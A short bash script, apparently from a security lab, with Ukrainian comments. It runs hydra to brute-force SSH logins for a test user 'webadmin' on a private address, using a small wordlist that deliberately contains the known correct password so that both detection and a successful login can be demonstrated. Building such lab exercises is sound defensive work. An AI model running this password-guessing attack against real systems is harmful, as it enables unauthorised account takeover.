#!/usr/bin/env bash
# Виконати на attacker. Перебір пароля SSH проти тестового користувача webadmin.
# Список паролів містить навмисно відомий правильний пароль (Summer2024) серед
# кількох неправильних — для демонстрації і виявлення, і (за потреби) успішного входу.
set -euo pipefail
TARGET=10.70.2.20

cat > wordlist.txt <<'EOF'
password
123456
qwerty
admin123
Summer2024
letmein
EOF

echo "=== SSH brute force проти $TARGET (користувач webadmin) ==="
hydra -l webadmin -P wordlist.txt -t 4 -f "ssh://$TARGET" -o ssh_bruteforce_result.txt || true
cat ssh_bruteforce_result.txt
